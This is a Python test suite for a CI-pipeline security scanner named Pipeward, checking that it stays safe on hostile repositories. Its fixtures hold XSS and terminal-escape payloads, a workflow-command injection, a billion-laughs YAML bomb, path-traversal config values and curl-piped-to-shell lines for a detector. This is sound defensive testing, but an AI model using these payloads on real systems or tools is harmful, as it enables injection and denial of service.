"""Pipeward's own security: it reads files an attacker controls (a pull request
can change any workflow), so it must stay safe on hostile input.

Each test here pins one guarantee from SECURITY.md / docs/threat-model.md:

* reports never carry terminal escapes, bidi overrides or live HTML/Markdown
  from scanned files (output injection);
* hostile YAML (alias bombs, deep nesting, huge lines, binary) cannot hang
  or crash a scan (denial of service);
* a scan never executes content and never opens a network connection;
* symlinks and config paths cannot make it read or write outside the repo.
"""

from __future__ import annotations

import json
import os
import re
import socket
import subprocess
import sys
import time
from pathlib import Path

import pytest
from conftest import FIXED_NOW, write_tree

from pipeward.cli import main
from pipeward.core.config import ConfigError, find_config, load_config
from pipeward.core.engine import MAX_EVIDENCE, scan
from pipeward.core.models import ScanConfig
from pipeward.core.sanitize import clean, clean_value
from pipeward.emitters.codequality_emitter import emit_codequality
from pipeward.emitters.github_emitter import emit_github
from pipeward.emitters.html_emitter import emit_html
from pipeward.emitters.json_emitter import emit_json
from pipeward.emitters.md_emitter import _cell, _code, emit_markdown
from pipeward.emitters.sarif_emitter import emit_sarif

EMITTERS = {
    "json": emit_json,
    "html": emit_html,
    "sarif": emit_sarif,
    "md": emit_markdown,
    "github": emit_github,
    "gitlab": emit_codequality,
}

# Job/step names and a run line stuffed with terminal escapes (ESC/BEL/CSI/OSC),
# a bidi override, HTML, Markdown image/link payloads and a workflow command.
# YAML double-quoted escapes keep this source file itself free of raw controls.
HOSTILE_WORKFLOW = r"""on: pull_request_target
permissions: {}
jobs:
  "evil\e[31m<img src=x onerror=alert(1)>\u202e":
    runs-on: ubuntu-latest
    steps:
      - name: "step\e]0;pwned\a ![t](https://example.invalid/p.png) [l](javascript:alert(1)) | x"
        run: "echo \"${{ github.event.pull_request.title }}\" \e[2J\n::error::injected <script>alert(1)</script>"
"""

CONTROL_CHARS = ["\x1b", "\x07", "\x9b", "\u202e"]


@pytest.fixture()
def hostile_report(tmp_path: Path):
    write_tree(tmp_path, {".github/workflows/evil.yml": HOSTILE_WORKFLOW})
    return scan(tmp_path, ScanConfig(), now=FIXED_NOW)


# -- output injection -------------------------------------------------------------------


def test_clean_escapes_controls_and_bidi_but_keeps_normal_text():
    assert clean("a\x1b[31mb") == "a\\x1b[31mb"
    assert clean("x\x07") == "x\\x07"
    assert clean("abc\u202edef") == "abc\\u202edef"
    assert clean("zero\u200bwidth\ufeff") == "zero\\u200bwidth\\ufeff"
    keep = "tab\there\nnew line — ünïcødé ✓ 漢字"
    assert clean(keep) == keep
    assert clean_value({"k\x1b": ["v\x07", ("t\x1b",)]}) == {"k\\x1b": ["v\\x07", ("t\\x1b",)]}


def test_hostile_report_fields_are_clean(hostile_report):
    assert hostile_report.findings, "the hostile workflow is still a pwn-able workflow"
    blob = json.dumps(hostile_report.to_dict(), ensure_ascii=False)
    for ch in CONTROL_CHARS:
        assert ch not in blob


@pytest.mark.parametrize("fmt", sorted(EMITTERS))
def test_no_control_characters_in_any_format(hostile_report, fmt):
    out = EMITTERS[fmt](hostile_report)
    for ch in CONTROL_CHARS:
        assert ch not in out, f"{fmt} output carries {ch!r}"


def test_html_report_has_no_live_markup(hostile_report):
    html = emit_html(hostile_report)
    assert "<img src=x" not in html
    assert "<script>alert" not in html
    assert "&lt;img src=x" in html  # shown, escaped


def test_markdown_report_has_no_live_markup_images_or_links(hostile_report):
    md = emit_markdown(hostile_report)
    assert "<img" not in md
    assert "<script" not in md
    assert "![t](" not in md  # no remote image (tracking pixel) can render
    assert "](javascript:" not in md


def test_markdown_escaping_helpers():
    assert _cell("a|b") == "a\\|b"
    assert _cell("<b>&") == "&lt;b&gt;&amp;"
    assert _cell("![x](y)") == "\\!\\[x\\](y)"
    assert _cell("multi\n  line") == "multi line"
    assert "`" not in _code("a`b") and _code("a|b") == "a\\|b"


def test_github_annotations_cannot_inject_workflow_commands(hostile_report):
    out = emit_github(hostile_report)
    lines = out.splitlines()
    assert lines
    # Every line is one of ours; the payload's '::error::injected' stays inside data.
    assert all(line.startswith(("::error ", "::warning ", "::notice ")) for line in lines)
    assert not any("::error::injected" in line.split("::", 2)[1] for line in lines)


def test_cli_console_output_is_clean(tmp_path: Path):
    write_tree(tmp_path / "repo", {".github/workflows/evil.yml": HOSTILE_WORKFLOW})
    proc = subprocess.run(
        [sys.executable, "-m", "pipeward", "scan", str(tmp_path / "repo"), "--no-config"]
        + ["--format", "github", "--out", str(tmp_path / "out"), "-v", "--fail-on", "P1"],
        capture_output=True,
        env={**os.environ, "PYTHONIOENCODING": "utf-8"},
        timeout=120,
    )
    assert proc.returncode == 1
    both = proc.stdout + proc.stderr
    for ch in CONTROL_CHARS:
        assert ch.encode("utf-8") not in both


# -- denial of service ------------------------------------------------------------------


def _billion_laughs() -> str:
    lines = ['a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]']
    for i in range(1, 10):
        prev, cur = chr(96 + i), chr(97 + i)
        lines.append(f"{cur}: &{cur} [" + ",".join([f"*{prev}"] * 9) + "]")
    return "\n".join(lines) + "\non: push\njobs:\n  j:\n    runs-on: *j\n    steps: []\n"


def test_hostile_yaml_is_refused_not_fatal(tmp_path: Path):
    write_tree(
        tmp_path,
        {
            ".github/workflows/bomb.yml": _billion_laughs(),
            ".github/workflows/deep.yml": "on: push\njobs:\n  j:\n    steps:\n      - run: "
            + "[" * 5000
            + "]" * 5000
            + "\n",
            ".github/workflows/ok.yml": "on: push\npermissions: {}\njobs:\n  j:\n"
            "    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n",
        },
    )
    (tmp_path / ".github/workflows/bin.yml").write_bytes(b"\xff\xfe\x00\x01" * 1000)
    start = time.monotonic()
    report = scan(tmp_path, ScanConfig(), now=FIXED_NOW)
    assert time.monotonic() - start < 30
    skipped = {s["file"] for s in report.skipped}
    assert {
        ".github/workflows/bomb.yml",
        ".github/workflows/deep.yml",
        ".github/workflows/bin.yml",
    } <= skipped
    assert ".github/workflows/ok.yml" in report.files_scanned


def test_huge_repeated_expression_line_is_linear_and_deduplicated(tmp_path: Path):
    run = "echo " + "${{ github.event.issue.title }} " * 20000
    write_tree(
        tmp_path,
        {
            ".github/workflows/w.yml": "on: issues\njobs:\n  j:\n    runs-on: x\n"
            f"    steps:\n      - run: {run}\n"
        },
    )
    start = time.monotonic()
    report = scan(tmp_path, ScanConfig(), now=FIXED_NOW)
    assert time.monotonic() - start < 30  # was quadratic: minutes before the fix
    injections = [f for f in report.findings if f.kind == "expression-injection"]
    assert len(injections) == 1  # 20,000 identical hits collapse to one finding
    assert all(len(f.evidence) <= MAX_EVIDENCE for f in report.findings)


# -- never executes, never phones home --------------------------------------------------

PAYLOADS = {
    ".github/workflows/w.yml": "on: pull_request_target\njobs:\n  j:\n    runs-on: x\n"
    "    steps:\n      - run: touch PWNED_GHA\n"
    "      - uses: ./.github/actions/local\n",
    ".github/actions/local/action.yml": "runs:\n  using: composite\n  steps:\n"
    "    - run: touch PWNED_ACTION\n      shell: bash\n",
    ".gitlab-ci.yml": "before_script: [touch PWNED_GL]\nj:\n  script: [touch PWNED_GL2]\n",
    "Jenkinsfile": "pipeline { agent any\n stages { stage('a') { steps { sh 'touch PWNED_JK' } } } }\n",
    "azure-pipelines.yml": "steps:\n  - script: touch PWNED_AZ\n",
    ".gitea/workflows/w.yml": "on: push\njobs:\n  j:\n    runs-on: x\n"
    "    steps:\n      - run: touch PWNED_GT\n",
    ".forgejo/workflows/w.yml": "on: push\njobs:\n  j:\n    runs-on: x\n"
    "    steps:\n      - run: touch PWNED_FJ\n",
    # A Python file named like a stdlib module must never be imported.
    "json.py": "open('PWNED_PY', 'w').close()\n",
}


def test_scan_never_executes_content_or_opens_sockets(tmp_path: Path, monkeypatch):
    repo = write_tree(tmp_path / "repo", PAYLOADS)

    def forbidden(*_a, **_k):
        raise AssertionError("pipeward tried to run a process or open a socket")

    monkeypatch.setattr(subprocess, "Popen", forbidden)
    monkeypatch.setattr(os, "system", forbidden)
    monkeypatch.setattr(socket, "socket", forbidden)
    monkeypatch.setattr(socket, "create_connection", forbidden)
    monkeypatch.setattr(socket, "getaddrinfo", forbidden)

    report = scan(repo, ScanConfig(), now=FIXED_NOW)
    assert len(report.files_scanned) >= 7
    for emit in EMITTERS.values():
        emit(report)
    assert (
        main(["scan", str(repo), "--no-config", "--format", "all", "--out", str(tmp_path / "o")])
        == 0
    )
    assert not [p for p in tmp_path.rglob("PWNED*")]


# -- filesystem boundaries --------------------------------------------------------------


def _symlink_or_skip(link: Path, target: Path) -> None:
    try:
        link.symlink_to(target)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks are not available on this system")


def test_symlinked_pipeline_file_is_not_followed(tmp_path: Path):
    secret = tmp_path / "outside" / "host-secret.yml"
    write_tree(tmp_path / "outside", {"host-secret.yml": "on: push\n# HOST_SECRET_MARKER\n"})
    wf = tmp_path / "repo" / ".github" / "workflows"
    wf.mkdir(parents=True)
    _symlink_or_skip(wf / "leak.yml", secret)
    report = scan(tmp_path / "repo", ScanConfig(), now=FIXED_NOW)
    assert "HOST_SECRET_MARKER" not in json.dumps(report.to_dict())
    assert any(s["reason"] == "symlink not followed" for s in report.skipped)


def test_symlinked_config_is_refused(tmp_path: Path):
    write_tree(tmp_path / "outside", {"cfg.yml": "exclude: ['**']\n"})
    (tmp_path / "repo").mkdir()
    _symlink_or_skip(tmp_path / "repo" / ".pipeward.yml", tmp_path / "outside" / "cfg.yml")
    with pytest.raises(ConfigError, match="symlinked"):
        find_config(tmp_path / "repo")


@pytest.mark.parametrize("key", ["out", "baseline"])
@pytest.mark.parametrize("value", ["../escape", "sub/../../escape", "/abs/path"])
def test_config_paths_cannot_leave_the_repo(tmp_path: Path, key: str, value: str):
    cfg = write_tree(tmp_path, {".pipeward.yml": f"{key}: {value}\n"}) / ".pipeward.yml"
    with pytest.raises(ConfigError, match="inside"):
        load_config(cfg)


@pytest.mark.parametrize("key", ["out", "baseline"])
def test_config_paths_inside_the_repo_are_fine(tmp_path: Path, key: str):
    cfg = write_tree(tmp_path, {".pipeward.yml": f"{key}: sub/./file\n"}) / ".pipeward.yml"
    assert getattr(load_config(cfg), key) == "sub/./file"


def test_escaping_config_makes_the_cli_exit_2(tmp_path: Path, capsys):
    repo = write_tree(tmp_path / "repo", {".pipeward.yml": "out: ../../pwned-dir\n"})
    assert main(["scan", str(repo)]) == 2
    assert "inside" in capsys.readouterr().err
    assert not (tmp_path / "pwned-dir").exists()


# --- what a hostile project tries against pipeward itself ---------------------


def _repo(tmp_path: Path) -> Path:
    repo = tmp_path / "repo"
    (repo / ".github" / "workflows").mkdir(parents=True)
    (repo / ".github" / "workflows" / "ci.yml").write_text("on: push\njobs: {}\n", encoding="utf-8")
    return repo


def _link(link: Path, target: Path, folder: bool = False) -> None:
    try:
        link.symlink_to(target, target_is_directory=folder)
    except OSError:
        pytest.skip("this system does not allow symbolic links here")


def test_a_planted_link_does_not_make_the_report_overwrite_a_file(tmp_path: Path, monkeypatch):
    from pipeward.cli import main

    repo, mine = _repo(tmp_path), tmp_path / "mine.txt"
    mine.write_text("mine", encoding="utf-8")
    (repo / "out").mkdir()
    _link(repo / "out" / "report.html", mine)
    _link(repo / "baseline.json", mine)
    monkeypatch.chdir(repo)
    assert main(["scan", ".", "--format", "html", "--out", "out"]) == 2
    assert main(["scan", ".", "--format", "none", "--write-baseline", "baseline.json"]) == 2
    assert mine.read_text(encoding="utf-8") == "mine"


def test_a_planted_output_folder_is_refused(tmp_path: Path, monkeypatch):
    from pipeward.cli import main

    repo, outside = _repo(tmp_path), tmp_path / "outside"
    outside.mkdir()
    _link(repo / "out", outside, folder=True)
    monkeypatch.chdir(repo)
    assert main(["scan", ".", "--format", "html", "--out", "out"]) == 2
    assert not list(outside.iterdir())


@pytest.mark.parametrize("fragment", ["${{ ", "curl ", "curl x | ", "wget -q "])
def test_repeated_fragments_take_linear_time(tmp_path: Path, fragment: str):
    repo = _repo(tmp_path)
    body = json.dumps(fragment * (150_000 // len(fragment)))
    (repo / ".github" / "workflows" / "ci.yml").write_text(
        f"on: push\njobs: {{a: {{runs-on: x, steps: [{{run: {body}}}]}}}}\n", encoding="utf-8"
    )
    began = time.perf_counter()
    scan(repo, ScanConfig())
    assert time.perf_counter() - began < 15


def test_an_expression_after_an_unclosed_one_is_still_read(tmp_path: Path):
    repo = _repo(tmp_path)
    (repo / ".github" / "workflows" / "ci.yml").write_text(
        "on: pull_request_target\njobs:\n  a:\n    runs-on: x\n    steps:\n"
        "      - run: echo ${{ x ${{ github.event.pull_request.title }}\n",
        encoding="utf-8",
    )
    assert "expression-injection" in {f.kind for f in scan(repo, ScanConfig()).findings}


@pytest.mark.parametrize(
    "line",
    ["curl a curl https://x.example/i.sh | sh", "curl https://curl.example/wget | sudo bash"],
)
def test_download_piped_to_a_shell_is_found_with_several_downloads(line: str):
    from pipeward.rules.integrity import DOWNLOAD_RE, PIPE_TO_SHELL_RE

    assert PIPE_TO_SHELL_RE.search(line)
    assert DOWNLOAD_RE.search(line)


def test_the_action_does_not_import_python_from_the_project():
    """`python -m x` and `python -` look for modules in the current folder: the checkout."""
    text = (Path(__file__).parents[1] / "action.yml").read_text(encoding="utf-8")
    calls = [ln.strip() for ln in text.splitlines() if re.match(r"\s*python3?\s", ln)]
    assert calls and all(" -I " in c for c in calls), calls


def test_the_ai_key_does_not_follow_a_redirect():
    from pipeward.ai import _NoRedirect

    assert _NoRedirect().redirect_request(None, None, 302, "", {}, "https://other.example") is None
